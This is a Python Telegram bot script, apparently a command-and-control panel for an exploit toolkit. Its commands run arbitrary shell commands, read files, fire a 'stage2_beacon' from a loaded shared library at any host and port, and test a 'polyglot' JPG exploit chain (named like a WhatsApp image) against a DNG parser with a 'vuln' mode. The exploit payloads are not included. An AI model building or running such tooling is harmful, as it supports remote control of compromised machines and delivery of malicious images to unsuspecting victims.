#!/usr/bin/env python3
import asyncio
import ctypes
import os
import platform
import sys
import time
from functools import wraps
from pathlib import Path

from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes

TOKEN = os.environ.get("BOT_TOKEN", "").strip()
ADMIN_ID = int(os.environ.get("ADMIN_ID", "0").strip() or 0)
PORT = int(os.environ.get("PORT", "10000"))
BASE_URL = (os.environ.get("WEBHOOK_URL") or os.environ.get("RENDER_EXTERNAL_URL") or "").strip()
WEBHOOK_SECRET = os.environ.get("WEBHOOK_SECRET", "").strip() or None
START_TIME = time.time()
ROOT = Path(__file__).resolve().parent
CHUNK = 3500


def is_admin(update: Update) -> bool:
    if ADMIN_ID == 0:
        return False
    uid = update.effective_user.id if update.effective_user else 0
    cid = update.effective_chat.id if update.effective_chat else 0
    return ADMIN_ID in (uid, cid)


def admin(func):
    @wraps(func)
    async def wrapper(update: Update, context: ContextTypes.DEFAULT_TYPE):
        if not is_admin(update):
            await update.message.reply_text("unauthorized")
            return
        return await func(update, context)
    return wrapper


async def send_long(update: Update, text: str):
    text = text if text else "(no output)"
    for i in range(0, len(text), CHUNK):
        await update.message.reply_text(text[i:i + CHUNK])


async def run_exec(args: list[str], timeout: int = 120) -> tuple[int, str]:
    proc = await asyncio.create_subprocess_exec(
        *args,
        cwd=str(ROOT),
        stdout=asyncio.subprocess.PIPE,
        stderr=asyncio.subprocess.STDOUT,
    )
    try:
        out, _ = await asyncio.wait_for(proc.communicate(), timeout=timeout)
    except asyncio.TimeoutError:
        proc.kill()
        out, _ = await proc.communicate()
        out += b"\n[timeout]"
    return proc.returncode, out.decode(errors="replace").strip()


async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    cid = update.effective_chat.id
    await update.message.reply_text(f"Salah4444 bot online\nchat_id={cid}\n/help للأوامر")


async def cmd_help(update: Update, context: ContextTypes.DEFAULT_TYPE):
    lines = [
        "/status — حالة السيرفر والمعمارية",
        "/id — معرف المحادثة والمستخدم",
        "/exec <cmd> — تنفيذ أمر شل",
        "/ls [dir] — عرض الملفات",
        "/cat <file> — قراءة ملف",
        "/beacon <host> <port> [timeout] — تشغيل stage2_beacon",
        "/chain [jpg] — اختبار polyglot كامل (سيرفر محلي + dlopen)",
        "/inspect <jpg> — فحص DNG/ZIP",
        "/dng check|vuln <jpg> — dng_parser",
        "/fuzz — توليد ملفات الفاز",
    ]
    await update.message.reply_text("\n".join(lines))


async def cmd_id(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id if update.effective_user else 0
    cid = update.effective_chat.id if update.effective_chat else 0
    await update.message.reply_text(f"user_id={uid}\nchat_id={cid}")


@admin
async def cmd_status(update: Update, context: ContextTypes.DEFAULT_TYPE):
    up = int(time.time() - START_TIME)
    txt = (
        f"arch={platform.machine()}\n"
        f"python={platform.python_version()}\n"
        f"uptime={up}s\n"
        f"root={ROOT}\n"
        f"port={PORT}\n"
        f"mode={'webhook' if BASE_URL else 'polling'}\n"
        f"admin={ADMIN_ID}"
    )
    await update.message.reply_text(txt)


@admin
async def cmd_exec(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("usage: /exec <command>")
        return
    cmd = " ".join(context.args)
    proc = await asyncio.create_subprocess_shell(
        cmd,
        cwd=str(ROOT),
        stdout=asyncio.subprocess.PIPE,
        stderr=asyncio.subprocess.STDOUT,
    )
    try:
        out, _ = await asyncio.wait_for(proc.communicate(), timeout=60)
    except asyncio.TimeoutError:
        proc.kill()
        out, _ = await proc.communicate()
        out += b"\n[timeout after 60s]"
    await send_long(update, f"$ {cmd}\n{out.decode(errors='replace').strip()}\nrc={proc.returncode}")


@admin
async def cmd_ls(update: Update, context: ContextTypes.DEFAULT_TYPE):
    target = ROOT / (context.args[0] if context.args else ".")
    if not target.exists():
        await update.message.reply_text(f"not found: {target.name}")
        return
    rows = []
    for p in sorted(target.iterdir(), key=lambda x: x.name):
        kind = "d" if p.is_dir() else "-"
        try:
            size = p.stat().st_size if p.is_file() else 0
        except OSError:
            size = 0
        rows.append(f"{kind} {size:>10} {p.name}")
    await send_long(update, f"{target}\n" + "\n".join(rows))


@admin
async def cmd_cat(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("usage: /cat <file>")
        return
    p = ROOT / context.args[0]
    if not p.is_file():
        await update.message.reply_text("not a file")
        return
    data = p.read_bytes()[:50000]
    await send_long(update, data.decode(errors="replace"))


def _lib_path() -> Path:
    arch = platform.machine().lower()
    if arch in ("x86_64", "amd64"):
        order = ["build/libstage_x86_64.so", "libstage_x86_64.so", "build/libstage.so", "libstage.so"]
    else:
        order = ["build/libstage.so", "libstage.so", "build/libstage_x86_64.so", "libstage_x86_64.so"]
    for name in order:
        p = ROOT / name
        if p.exists():
            return p
    raise FileNotFoundError("libstage shared object missing")


@admin
async def cmd_beacon(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if len(context.args) < 2:
        await update.message.reply_text("usage: /beacon <host> <port> [timeout_sec]")
        return
    host = context.args[0]
    try:
        port = int(context.args[1])
    except ValueError:
        await update.message.reply_text("port must be integer")
        return
    timeout = int(context.args[2]) if len(context.args) > 2 and context.args[2].isdigit() else 15
    try:
        lib = ctypes.CDLL(str(_lib_path()))
        fn = lib.stage2_beacon
        fn.argtypes = [ctypes.c_char_p, ctypes.c_ushort]
        fn.restype = ctypes.c_int
    except Exception as e:
        await update.message.reply_text(f"load error: {e}")
        return
    task = asyncio.to_thread(fn, host.encode(), port)
    try:
        rc = await asyncio.wait_for(task, timeout=timeout)
        await update.message.reply_text(f"stage2_beacon rc={rc}")
    except asyncio.TimeoutError:
        await update.message.reply_text(f"beacon timeout {timeout}s (server لم يرسل EXIT)")


@admin
async def cmd_chain(update: Update, context: ContextTypes.DEFAULT_TYPE):
    fname = context.args[0] if context.args else "IMG-20241224-WA0000.jpg"
    rc, out = await run_exec([sys.executable, "demo_chain.py", fname], timeout=120)
    await send_long(update, f"$ demo_chain.py {fname}\n{out}\nrc={rc}")


@admin
async def cmd_inspect(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("usage: /inspect <jpg>")
        return
    rc, out = await run_exec([sys.executable, "dng_inspect.py", context.args[0]], timeout=120)
    await send_long(update, f"$ dng_inspect.py {context.args[0]}\n{out}\nrc={rc}")


@admin
async def cmd_dng(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if len(context.args) < 2:
        await update.message.reply_text("usage: /dng check|vuln <jpg>")
        return
    exe = ROOT / "build" / "dng_parser"
    if not exe.exists():
        exe = ROOT / "dng_parser"
    if not exe.exists():
        await update.message.reply_text("dng_parser not built")
        return
    rc, out = await run_exec([str(exe), context.args[0], context.args[1]], timeout=120)
    await send_long(update, f"$ dng_parser {context.args[0]} {context.args[1]}\n{out}\nrc={rc}")


@admin
async def cmd_fuzz(update: Update, context: ContextTypes.DEFAULT_TYPE):
    rc, out = await run_exec([sys.executable, "fuzz_opcodes.py"], timeout=180)
    await send_long(update, f"$ fuzz_opcodes.py\n{out}\nrc={rc}")


def main():
    if not TOKEN:
        raise SystemExit("BOT_TOKEN missing")
    application = Application.builder().token(TOKEN).build()
    application.add_handler(CommandHandler("start", cmd_start))
    application.add_handler(CommandHandler("help", cmd_help))
    application.add_handler(CommandHandler("id", cmd_id))
    application.add_handler(CommandHandler("status", cmd_status))
    application.add_handler(CommandHandler("exec", cmd_exec))
    application.add_handler(CommandHandler("ls", cmd_ls))
    application.add_handler(CommandHandler("cat", cmd_cat))
    application.add_handler(CommandHandler("beacon", cmd_beacon))
    application.add_handler(CommandHandler("chain", cmd_chain))
    application.add_handler(CommandHandler("inspect", cmd_inspect))
    application.add_handler(CommandHandler("dng", cmd_dng))
    application.add_handler(CommandHandler("fuzz", cmd_fuzz))

    if BASE_URL:
        path = "/webhook"
        kwargs = dict(
            listen="0.0.0.0",
            port=PORT,
            url_path=path,
            webhook_url=f"{BASE_URL.rstrip('/')}{path}",
            drop_pending_updates=True,
            allowed_updates=Update.ALL_TYPES,
        )
        if WEBHOOK_SECRET:
            kwargs["secret_token"] = WEBHOOK_SECRET
        application.run_webhook(**kwargs)
    else:
        application.run_polling(drop_pending_updates=True, allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()
